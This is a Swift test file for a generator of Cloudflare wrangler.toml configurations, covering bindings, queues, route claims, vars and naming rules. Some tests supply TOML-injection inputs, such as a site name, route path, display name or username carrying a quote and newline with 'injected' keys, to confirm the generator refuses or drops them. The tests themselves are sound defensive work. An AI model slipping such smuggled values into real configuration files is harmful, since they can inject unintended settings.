// Tests/AnglesiteCoreTests/WorkerCompositionTests.swift
import Testing
import Foundation
@testable import AnglesiteCore

private func worker(_ id: String, d1: Bool, kv: Bool, r2: Bool) -> WorkerDescriptor {
    WorkerDescriptor(
        id: id, displayName: id, description: "test fixture", group: "test",
        binding: .settingsActivated, resources: .init(needsD1: d1, needsKV: kv, needsR2: r2)
    )
}

private func runningExperiment(
    id: String = "homepage-hero",
    page: String = "/",
    goalKind: String = "pageview",
    goalPath: String? = "/contact/thanks/",
    status: String = "running"
) -> DomainConfig.Experiments.Experiment {
    .init(
        id: id, name: "Homepage headline", page: page,
        variant: .init(id: "b", name: "Fresh eggs headline", page: "/x/\(id)/b/"),
        split: 0.5,
        goal: .init(kind: goalKind, path: goalPath),
        status: status
    )
}

private let genericD1KVWorker = worker("generic-d1kv-fixture", d1: true, kv: true, r2: false)
private let indieauthWorker = worker("indieauth", d1: true, kv: true, r2: false)
private let micropubWorker = worker("micropub", d1: true, kv: true, r2: true)
private let websubWorker = worker("websub", d1: true, kv: true, r2: false)
private let microsubWorker = worker(WorkerComposition.microsubWorkerID, d1: true, kv: false, r2: false)
private let v2Workers = [genericD1KVWorker, indieauthWorker]
private let v3Workers = [genericD1KVWorker, indieauthWorker, micropubWorker, websubWorker]
private let webmentionWorker = worker(WorkerComposition.webmentionWorkerID, d1: false, kv: false, r2: false)
private let solidOidcWorker = worker(WorkerComposition.solidOidcWorkerID, d1: true, kv: false, r2: false)
private let solidPodWorker = worker(WorkerComposition.solidPodWorkerID, d1: false, kv: false, r2: true)
private let webdavWorker = worker(WorkerComposition.webdavWorkerID, d1: false, kv: false, r2: true)

@Suite("WorkerComposition")
struct WorkerCompositionTests {
    @Test("generates wrangler.toml with static assets and no social features")
    func staticOnly() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: []
        ).toml
        #expect(toml.contains("name = \"my-site\""))
        #expect(toml.contains("[assets]"))
        #expect(toml.contains("directory = \"dist\""))
        #expect(!toml.contains("[[d1_databases]]"))
    }

    @Test("mcpEnabled alone composes a Worker on an otherwise static-only site and claims /mcp")
    func mcpEnabledComposesWorker() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [],
            mcpEnabled: true
        ).toml
        #expect(toml.contains("main = \"worker/worker.ts\""))
        #expect(toml.contains("binding = \"ASSETS\""))
        #expect(toml.contains("run_worker_first = [\"/mcp\"]"))
    }

    @Test("mcpEnabled false on an otherwise static-only site composes no Worker")
    func mcpDisabledStaysStatic() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: []).toml
        #expect(!toml.contains("main = \"worker/worker.ts\""))
        #expect(!toml.contains("run_worker_first"))
    }

    @Test("generates wrangler.toml with webmention + indieauth (D1 + KV yes, R2 no)")
    func withSocialFeatures() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [genericD1KVWorker, indieauthWorker]
        ).toml
        #expect(toml.contains("name = \"my-site\""))
        #expect(toml.contains("[assets]"))
        #expect(toml.contains("[[d1_databases]]"))
        #expect(toml.contains("binding = \"DB\""))
        #expect(toml.contains("binding = \"AUTH_DB\""))
        #expect(toml.contains("migrations_dir = \"worker/migrations\""))
        #expect(toml.contains("[[kv_namespaces]]"))
        #expect(toml.contains("binding = \"SOCIAL_KV\""))
        #expect(toml.contains("binding = \"ASSETS\""))
        // No route claims → no run_worker_first at all (#746): unclaimed paths stay asset-first,
        // and the worker still receives its endpoints via Cloudflare's asset-miss fallback.
        #expect(!toml.contains("run_worker_first"))
        #expect(toml.contains("# Secrets required for IndieAuth (set with `wrangler secret put <NAME>`):"))
        #expect(toml.contains("# TOKEN_SIGNING_KEY, INDIEAUTH_OWNER_PASSWORD"))
        #expect(!toml.contains("[secrets]"))
        #expect(toml.contains("[observability]"))
        #expect(!toml.contains("[[r2_buckets]]"))
    }

    @Test("generates wrangler.toml with V-2 workers (D1 yes, R2 no — micropub is V-3)")
    func v2Features() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: v2Workers
        ).toml
        #expect(toml.contains("[[d1_databases]]"))
        #expect(toml.contains("[[kv_namespaces]]"))
        #expect(!toml.contains("[[r2_buckets]]"))
    }

    @Test("generates wrangler.toml with V-3 workers (D1 + R2 — micropub needs media)")
    func v3Features() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: v3Workers
        ).toml
        #expect(toml.contains("[[d1_databases]]"))
        #expect(toml.contains("[[kv_namespaces]]"))
        #expect(toml.contains("[[r2_buckets]]"))
        #expect(toml.contains("binding = \"MEDIA\""))
    }

    @Test("writes provisioned Cloudflare resource ids into wrangler.toml")
    func provisionedResources() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: v3Workers,
            resources: .init(d1DatabaseID: "d1-id", kvNamespaceID: "kv-id", r2BucketName: "custom-media")
        ).toml

        #expect(toml.contains("database_id = \"d1-id\""))
        #expect(toml.contains("id = \"kv-id\""))
        #expect(toml.contains("bucket_name = \"custom-media\""))
    }

    @Test("rejects site names containing TOML-unsafe characters")
    func rejectsInvalidSiteName() {
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.generateWranglerToml(
                siteName: "my\"site\ninjected",
                workers: []
            )
        }
    }

    // MARK: - wrangler naming rules (#1750)

    /// Mirrors the two wrangler config-validation rules that crash-looped every local
    /// `wrangler dev` session on a UUID-identified site (#1750): `name` must be lowercase
    /// alphanumerics/underscores/dashes, and every `bucket_name` must be lowercase
    /// alphanumerics/hyphens, 3–63 characters, starting and ending alphanumeric. Written
    /// independently of `WorkerSiteName`'s own validators so this test checks the *generated
    /// TOML*, not that the generator agrees with itself.
    private func wranglerNamingProblems(in toml: String) -> [String] {
        var problems: [String] = []
        // Only the top-level `name` is the Worker name; once a `[table]` header has been seen, a
        // `name = "…"` key is a binding name (e.g. a Durable Object's `name = "POD"`), which
        // wrangler does not hold to the lowercase rule.
        var inTable = false
        for line in toml.split(separator: "\n") {
            if line.hasPrefix("[") { inTable = true }
            if !inTable, line.hasPrefix("name = \""), let value = quotedValue(String(line)) {
                if value.range(of: #"^[a-z0-9_][a-z0-9_-]*$"#, options: .regularExpression) == nil {
                    problems.append("name \"\(value)\" is not lowercase alphanumeric with dashes")
                }
            }
            if line.hasPrefix("bucket_name = \""), let value = quotedValue(String(line)) {
                if value.range(of: #"^[a-z0-9][a-z0-9-]{1,61}[a-z0-9]$"#, options: .regularExpression) == nil {
                    problems.append("bucket_name \"\(value)\" violates the R2 bucket-name rule")
                }
            }
        }
        return problems
    }

    private func quotedValue(_ line: String) -> String? {
        guard let open = line.firstIndex(of: "\""), let close = line.lastIndex(of: "\""), open < close else { return nil }
        return String(line[line.index(after: open)..<close])
    }

    @Test("a raw uppercase UUID site id is refused up front instead of reaching wrangler (#1750)")
    func rejectsRawUUIDSiteID() {
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.generateWranglerToml(
                siteName: "F0EF6A17-9948-4157-98CE-A6D8234BA0AF",
                workers: [solidPodWorker]
            )
        }
    }

    @Test("a UUID site id run through WorkerSiteName generates a config wrangler's name and bucket rules accept (#1750)")
    func derivedUUIDSiteNamePassesWranglerRules() throws {
        let siteName = WorkerSiteName.derive(from: "F0EF6A17-9948-4157-98CE-A6D8234BA0AF")
        // solid-pod (BLOBS) + micropub (MEDIA) exercise both derived-bucket emission sites; the
        // rest of v3 covers the D1/queue names alongside.
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: siteName,
            workers: v3Workers + [solidPodWorker, webdavWorker]
        ).toml
        #expect(toml.contains("name = \"f0ef6a17-9948-4157-98ce-a6d8234ba0af\""))
        #expect(toml.contains("bucket_name = \"f0ef6a17-9948-4157-98ce-a6d8234ba0af-pod-blobs\""))
        #expect(toml.contains("bucket_name = \"f0ef6a17-9948-4157-98ce-a6d8234ba0af-media\""))
        #expect(wranglerNamingProblems(in: toml).isEmpty, "\(wranglerNamingProblems(in: toml))")
    }

    @Test("the longest allowed derived name still yields wrangler-valid bucket names")
    func maxLengthDerivedNamePassesWranglerRules() throws {
        let siteName = WorkerSiteName.derive(from: String(repeating: "x", count: 200))
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: siteName,
            workers: [micropubWorker, solidPodWorker]
        ).toml
        #expect(wranglerNamingProblems(in: toml).isEmpty, "\(wranglerNamingProblems(in: toml))")
    }

    @Test("a provisioned R2 bucket name that breaks wrangler's rule is refused")
    func rejectsInvalidProvisionedBucketName() {
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.generateWranglerToml(
                siteName: "my-site",
                workers: [micropubWorker],
                resources: .init(r2BucketName: "Bad_Bucket")
            )
        }
    }

    @Test("a mixed-case site name is refused even though it is TOML-safe (wrangler requires lowercase)")
    func rejectsMixedCaseSiteName() {
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.generateWranglerToml(siteName: "MySite", workers: [])
        }
    }

    @Test("inboxCaptureEnabled adds an INBOX_KV binding and uncomments main even with no @dwk/* workers")
    func inboxCaptureAddsKVBinding() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true).toml
        #expect(toml.contains("main = \"worker/worker.ts\""))
        #expect(toml.contains("binding = \"INBOX_KV\""))
        #expect(toml.contains("id = \"\"  # filled by provisioning"))
    }

    @Test("inboxCaptureEnabled fills the provisioned namespace id when given")
    func inboxCaptureFillsProvisionedID() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true, inboxKVNamespaceID: "abc123").toml
        #expect(toml.contains("id = \"abc123\""))
    }

    @Test("inboxCaptureEnabled false omits the INBOX_KV binding")
    func inboxCaptureDisabledOmitsBinding() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: []).toml
        #expect(!toml.contains("INBOX_KV"))
        #expect(!toml.contains("main ="))
    }

    // MARK: - inbox forwarding (#1570)

    @Test("inboxCaptureEnabled + a plausible inboxForwardEmail emits a send_email binding and var")
    func inboxForwardingEmitsSendEmailBinding() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true, inboxForwardEmail: "owner@example.com").toml
        #expect(toml.contains("[[send_email]]"))
        #expect(toml.contains("name = \"SEND_EMAIL\""))
        #expect(toml.contains("destination_address = \"owner@example.com\""))
        #expect(toml.contains("INBOX_FORWARD_EMAIL = \"owner@example.com\""))
    }

    @Test("inboxForwardEmail nil omits the send_email binding and var")
    func inboxForwardingOmittedWithoutEmail() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true).toml
        #expect(!toml.contains("send_email"))
        #expect(!toml.contains("INBOX_FORWARD_EMAIL"))
    }

    @Test("inboxForwardEmail is ignored when inboxCaptureEnabled is false")
    func inboxForwardingIgnoredWhenCaptureDisabled() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], inboxForwardEmail: "owner@example.com").toml
        #expect(!toml.contains("send_email"))
        #expect(!toml.contains("INBOX_FORWARD_EMAIL"))
    }

    @Test("an implausible inboxForwardEmail (no @) omits the send_email binding and var")
    func inboxForwardingOmittedForImplausibleEmail() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true, inboxForwardEmail: "not-an-email").toml
        #expect(!toml.contains("send_email"))
        #expect(!toml.contains("INBOX_FORWARD_EMAIL"))
    }

    @Test("a TOML-unsafe inboxForwardEmail (embedded quote) omits the send_email binding and var")
    func inboxForwardingOmittedForUnsafeEmail() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true,
            inboxForwardEmail: "owner\"@example.com").toml
        #expect(!toml.contains("send_email"))
        #expect(!toml.contains("INBOX_FORWARD_EMAIL"))
    }

    @Test("route claims emit deterministic, sorted, deduplicated run_worker_first entries")
    func selectiveRunWorkerFirst() throws {
        let claims = [
            WorkerRouteClaim(path: "/token", match: .exact, methods: ["POST"], handler: "indieauth"),
            WorkerRouteClaim(path: "/authorize", match: .exact, methods: ["GET", "POST"], handler: "indieauth"),
            WorkerRouteClaim(path: "/authorize", match: .exact, methods: ["GET", "POST"], handler: "indieauth"),
            WorkerRouteClaim(
                path: "/.well-known/acme-challenge", match: .prefix, methods: ["GET"], handler: "acme",
                specificationURL: URL(string: "https://www.rfc-editor.org/rfc/rfc8555")),
        ]
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker], routeClaims: claims).toml
        #expect(toml.contains(
            #"run_worker_first = ["/.well-known/acme-challenge", "/.well-known/acme-challenge/*", "/authorize", "/token"]"#
        ))
        // Regeneration is byte-stable regardless of claim order.
        let regenerated = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker], routeClaims: claims.reversed()).toml
        #expect(toml == regenerated)
    }

    @Test("run_worker_first is omitted entirely when there are no active dynamic routes")
    func omitsRunWorkerFirstWithoutClaims() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [genericD1KVWorker, indieauthWorker]).toml
        #expect(!toml.contains("run_worker_first"))
        #expect(toml.contains("binding = \"ASSETS\""))
    }

    @Test("inbox capture claims /inbox as a worker-first route")
    func inboxCaptureClaimsRoute() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true).toml
        #expect(toml.contains(#"run_worker_first = ["/inbox"]"#))
    }

    @Test("withCatalogClaims leaves claims untouched on a static-only site (#1659)")
    func withCatalogClaimsNoOpWhenStatic() {
        let claims = [WorkerRouteClaims.OwnedClaim(owner: "indieauth", claim: WorkerComposition.mcpRouteClaim)]
        let result = WorkerComposition.withCatalogClaims(claims, workers: [])
        #expect(result == claims)
    }

    @Test("withCatalogClaims appends both catalog claims once the social layer is composed (#1659, #1661)")
    func withCatalogClaimsAppendsWhenSocial() {
        let result = WorkerComposition.withCatalogClaims([], workers: [indieauthWorker])
        #expect(result.map(\.owner) == [WorkerComposition.apiCatalogOwnerID, WorkerComposition.aiCatalogOwnerID])
        #expect(result.map(\.claim) == [WorkerComposition.apiCatalogRouteClaim, WorkerComposition.aiCatalogRouteClaim])
    }

    @Test("the catalog claims reach run_worker_first via generateWranglerToml (#1659, #1661)")
    func catalogClaimsReachRunWorkerFirst() throws {
        let owned = WorkerRouteClaims.wellKnownClaims(
            WorkerComposition.withCatalogClaims([], workers: [indieauthWorker]))
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker], routeClaims: owned.map(\.claim)).toml
        #expect(toml.contains(#""/.well-known/api-catalog""#))
        #expect(toml.contains(#""/.well-known/ai-catalog.json""#))
    }

    @Test("static-only sites emit no run_worker_first")
    func staticOnlyOmitsRunWorkerFirst() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: []).toml
        #expect(!toml.contains("run_worker_first"))
    }

    @Test("an unvalidated route claim path is refused, not interpolated into TOML")
    func rejectsInvalidRouteClaim() {
        let hostile = WorkerRouteClaim(
            path: "/a\"]\ninjected = true", match: .exact, methods: ["GET"], handler: "x")
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.generateWranglerToml(
                siteName: "my-site", workers: [indieauthWorker], routeClaims: [hostile])
        }
    }

    @Test("composition runs full claim validation, not just path syntax")
    func rejectsSemanticallyInvalidRouteClaim() {
        // Valid path, invalid methods (HEAD without paired GET) — only full validation catches it.
        let headOnly = WorkerRouteClaim(
            path: "/status", match: .exact, methods: ["HEAD"], handler: "x")
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.generateWranglerToml(
                siteName: "my-site", workers: [indieauthWorker], routeClaims: [headOnly])
        }
    }

    @Test("webmention receive adds a WEBMENTION_INBOX D1 binding on the shared database")
    func webmentionAddsInboxBinding() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [webmentionWorker],
            resources: .init(d1DatabaseID: "d1-id")
        ).toml
        #expect(toml.contains("binding = \"WEBMENTION_INBOX\""))
        #expect(toml.contains("database_id = \"d1-id\""))
    }

    @Test("no webmention worker means no WEBMENTION_INBOX binding")
    func noWebmentionOmitsInboxBinding() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [indieauthWorker]).toml
        #expect(!toml.contains("WEBMENTION_INBOX"))
    }

    @Test("webmention receive adds queue producer/consumer blocks")
    func webmentionAddsQueueBlocks() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [webmentionWorker],
            resources: .init(queueName: "my-site-webmention")
        ).toml
        #expect(toml.contains("[[queues.producers]]"))
        #expect(toml.contains("[[queues.consumers]]"))
        #expect(toml.contains("queue = \"my-site-webmention\""))
        #expect(toml.contains("binding = \"WEBMENTION_QUEUE\""))
    }

    @Test("webmention queue name defaults to a deterministic placeholder before provisioning")
    func webmentionQueueDefaultsUnprovisioned() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [webmentionWorker]).toml
        #expect(toml.contains("queue = \"my-site-webmention\""))
    }

    @Test("websub adds a WEBSUB_DB D1 binding on the shared database")
    func websubAddsStoreBinding() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [websubWorker],
            resources: .init(d1DatabaseID: "d1-id")
        ).toml
        #expect(toml.contains("binding = \"WEBSUB_DB\""))
        #expect(toml.contains("database_id = \"d1-id\""))
    }

    @Test("no websub worker means no WEBSUB_DB binding or websub queue")
    func noWebsubOmitsHubBindings() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [webmentionWorker]).toml
        #expect(!toml.contains("WEBSUB_DB"))
        #expect(!toml.contains("WEBSUB_QUEUE"))
        #expect(!toml.contains("my-site-websub"))
    }

    @Test("websub adds its own queue producer/consumer blocks, separate from webmention's")
    func websubAddsQueueBlocks() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [webmentionWorker, websubWorker],
            resources: .init(queueName: "my-site-webmention", websubQueueName: "my-site-websub")
        ).toml
        #expect(toml.contains("binding = \"WEBMENTION_QUEUE\""))
        #expect(toml.contains("queue = \"my-site-webmention\""))
        #expect(toml.contains("binding = \"WEBSUB_QUEUE\""))
        #expect(toml.contains("queue = \"my-site-websub\""))
    }

    @Test("websub queue name defaults to a deterministic placeholder before provisioning")
    func websubQueueDefaultsUnprovisioned() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [websubWorker]).toml
        #expect(toml.contains("queue = \"my-site-websub\""))
    }

    @Test("websub alone (no webmention) with a known site URL emits a SITE_URL var")
    func websubEmitsSiteURL() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [websubWorker], siteURL: "https://my-site.example").toml
        #expect(toml.contains("[vars]"))
        #expect(toml.contains("SITE_URL = \"https://my-site.example\""))
    }

    @Test("webmention receive with a known site URL emits a SITE_URL var")
    func webmentionEmitsSiteURL() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [webmentionWorker], siteURL: "https://my-site.example").toml
        #expect(toml.contains("[vars]"))
        #expect(toml.contains("SITE_URL = \"https://my-site.example\""))
    }

    @Test("webmention receive with no known site URL omits the vars block")
    func webmentionOmitsSiteURLWhenUnknown() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [webmentionWorker]).toml
        #expect(!toml.contains("[vars]"))
        #expect(!toml.contains("SITE_URL"))
    }

    // MARK: - Microsub reader (V-4.3, #365)

    @Test("microsub adds a MICROSUB_DB D1 binding on the shared database")
    func microsubAddsStoreBinding() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [microsubWorker],
            resources: .init(d1DatabaseID: "d1-id")
        ).toml
        #expect(toml.contains("binding = \"MICROSUB_DB\""))
        #expect(toml.contains("database_id = \"d1-id\""))
    }

    @Test("no microsub worker means no MICROSUB_DB binding or microsub queue")
    func noMicrosubOmitsReaderBindings() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [webmentionWorker]).toml
        #expect(!toml.contains("MICROSUB_DB"))
        #expect(!toml.contains("MICROSUB_QUEUE"))
        #expect(!toml.contains("my-site-microsub"))
    }

    @Test("microsub adds its own queue producer/consumer blocks, separate from webmention's/websub's")
    func microsubAddsQueueBlocks() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [webmentionWorker, websubWorker, microsubWorker],
            resources: .init(
                queueName: "my-site-webmention", websubQueueName: "my-site-websub",
                microsubQueueName: "my-site-microsub"
            )
        ).toml
        #expect(toml.contains("binding = \"WEBMENTION_QUEUE\""))
        #expect(toml.contains("binding = \"WEBSUB_QUEUE\""))
        #expect(toml.contains("binding = \"MICROSUB_QUEUE\""))
        #expect(toml.contains("queue = \"my-site-microsub\""))
    }

    @Test("microsub queue name defaults to a deterministic placeholder before provisioning")
    func microsubQueueDefaultsUnprovisioned() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [microsubWorker]).toml
        #expect(toml.contains("queue = \"my-site-microsub\""))
    }

    @Test("microsub adds a Cron Trigger for the feed poller")
    func microsubAddsCronTrigger() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [microsubWorker]).toml
        #expect(toml.contains("[triggers]"))
        #expect(toml.contains("crons = [\"0 * * * *\"]"))
    }

    @Test("no microsub worker means no Cron Trigger")
    func noMicrosubMeansNoCronTrigger() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [webmentionWorker]).toml
        #expect(!toml.contains("[triggers]"))
    }

    @Test("microsub alone (no webmention/websub) with a known site URL emits a SITE_URL var")
    func microsubEmitsSiteURL() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [microsubWorker], siteURL: "https://my-site.example").toml
        #expect(toml.contains("[vars]"))
        #expect(toml.contains("SITE_URL = \"https://my-site.example\""))
    }

    @Test("micropub adds a MICROPUB_DB D1 binding on the shared database")
    func micropubAddsDatabaseBinding() throws {
        let micropub = worker(WorkerComposition.micropubWorkerID, d1: true, kv: false, r2: true)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [micropub]).toml
        #expect(toml.contains("binding = \"MICROPUB_DB\""))
        #expect(toml.contains("database_name = \"my-site-social\""))
    }

    @Test("no micropub worker means no MICROPUB_DB binding")
    func noMicropubMeansNoDatabaseBinding() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: []).toml
        #expect(!toml.contains("MICROPUB_DB"))
    }

    @Test("micropub's MICROPUB_DB binding uses the provisioned database id when known")
    func micropubUsesProvisionedDatabaseID() throws {
        let micropub = worker(WorkerComposition.micropubWorkerID, d1: true, kv: false, r2: true)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [micropub],
            resources: .init(d1DatabaseID: "d1-existing")).toml
        // Find the MICROPUB_DB block specifically, not just any database_id in the file (the
        // generic DB block from needsD1 also emits one).
        let micropubBlock = try #require(toml.range(of: "binding = \"MICROPUB_DB\""))
        let tail = toml[micropubBlock.upperBound...]
        #expect(tail.contains("database_id = \"d1-existing\""))
    }

    @Test("activitypub adds a durable_objects.bindings block and a migrations block")
    func activitypubAddsDurableObjectBinding() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [activitypub]).toml
        #expect(toml.contains("[[durable_objects.bindings]]"))
        #expect(toml.contains("name = \"ACTOR\""))
        #expect(toml.contains("class_name = \"ActivityPubObject\""))
        #expect(toml.contains("[[migrations]]"))
        #expect(toml.contains("tag = \"v1\""))
        #expect(toml.contains("new_sqlite_classes = [\"ActivityPubObject\"]"))
    }

    @Test("no activitypub worker means no durable_objects or migrations block")
    func noActivitypubMeansNoDurableObjectBinding() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: []).toml
        #expect(!toml.contains("durable_objects"))
        #expect(!toml.contains("[[migrations]]"))
    }

    @Test("activitypub with a known display name emits an AP_DISPLAY_NAME var")
    func activitypubWithDisplayNameEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], displayName: "Alice's Blog"
        ).toml
        #expect(toml.contains("[vars]"))
        #expect(toml.contains("AP_DISPLAY_NAME = \"Alice's Blog\""))
    }

    @Test("activitypub with no known display name omits AP_DISPLAY_NAME but not other vars")
    func activitypubWithoutDisplayNameOmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [activitypub]).toml
        #expect(!toml.contains("AP_DISPLAY_NAME"))
    }

    @Test("displayName and siteURL vars coexist in one [vars] block when both are known")
    func displayNameAndSiteURLCoexist() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub, webmention],
            siteURL: "https://example.com", displayName: "Alice's Blog"
        ).toml
        let varsRange = try #require(toml.range(of: "[vars]"))
        let afterVars = toml[varsRange.upperBound...]
        #expect(afterVars.contains("SITE_URL = \"https://example.com\""))
        #expect(afterVars.contains("AP_DISPLAY_NAME = \"Alice's Blog\""))
    }

    @Test("a displayName containing a double quote is rejected, not interpolated raw into TOML")
    func displayNameWithDoubleQuoteIsRejected() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], displayName: "Alice\" INJECTED"
        ).toml
        #expect(!toml.contains("AP_DISPLAY_NAME"))
    }

    @Test("activitypub with a known handle override emits an AP_USERNAME var")
    func activitypubWithUsernameEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], apUsername: "alice"
        ).toml
        #expect(toml.contains("[vars]"))
        #expect(toml.contains("AP_USERNAME = \"alice\""))
    }

    @Test("activitypub with no handle override omits AP_USERNAME but not other vars")
    func activitypubWithoutUsernameOmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [activitypub]).toml
        #expect(!toml.contains("AP_USERNAME"))
    }

    @Test("apUsername and displayName vars coexist in one [vars] block when both are known")
    func apUsernameAndDisplayNameCoexist() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub],
            displayName: "Alice's Blog", apUsername: "alice"
        ).toml
        let varsRange = try #require(toml.range(of: "[vars]"))
        let afterVars = toml[varsRange.upperBound...]
        #expect(afterVars.contains("AP_DISPLAY_NAME = \"Alice's Blog\""))
        #expect(afterVars.contains("AP_USERNAME = \"alice\""))
    }

    @Test("an apUsername containing a double quote is rejected, not interpolated raw into TOML")
    func apUsernameWithDoubleQuoteIsRejected() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], apUsername: "alice\" INJECTED"
        ).toml
        #expect(!toml.contains("AP_USERNAME"))
    }

    @Test("an older actor's address and shared inbox reach the Worker, and are omitted otherwise (#2684)")
    func keptActorEmitsVars() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let kept = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], apActorSlug: "dwk", apSharedInbox: true).toml
        #expect(kept.contains("AP_ACTOR_SLUG = \"dwk\""))
        #expect(kept.contains("AP_SHARED_INBOX = \"true\""))

        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: false, kv: false, r2: false)
        for toml in [
            try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [activitypub]).toml,
            try WorkerComposition.generateWranglerToml(
                siteName: "my-site", workers: [webmention], apActorSlug: "dwk", apSharedInbox: true).toml,
        ] {
            #expect(!toml.contains("AP_ACTOR_SLUG"))
            #expect(!toml.contains("AP_SHARED_INBOX"))
        }
    }

    @Test("the setting for apps without DPoP reaches the Worker only with Micropub or Microsub (#2686)", arguments: [
        (WorkerComposition.micropubWorkerID, true, true),
        (WorkerComposition.microsubWorkerID, true, true),
        (WorkerComposition.micropubWorkerID, false, false),
        (WorkerComposition.webmentionWorkerID, true, false),
    ])
    func bearerTokensVar(workerID: String, allowed: Bool, emitted: Bool) throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [worker(workerID, d1: false, kv: false, r2: false)],
            bearerTokensSince: allowed ? "2026-12-23T23:45:00Z" : nil).toml
        #expect(toml.contains("INDIEAUTH_BEARER_TOKENS_SINCE = \"2026-12-23T23:45:00Z\"") == emitted)
        #expect(toml.contains("INDIEAUTH_BEARER_TOKENS_SINCE") == emitted)
    }

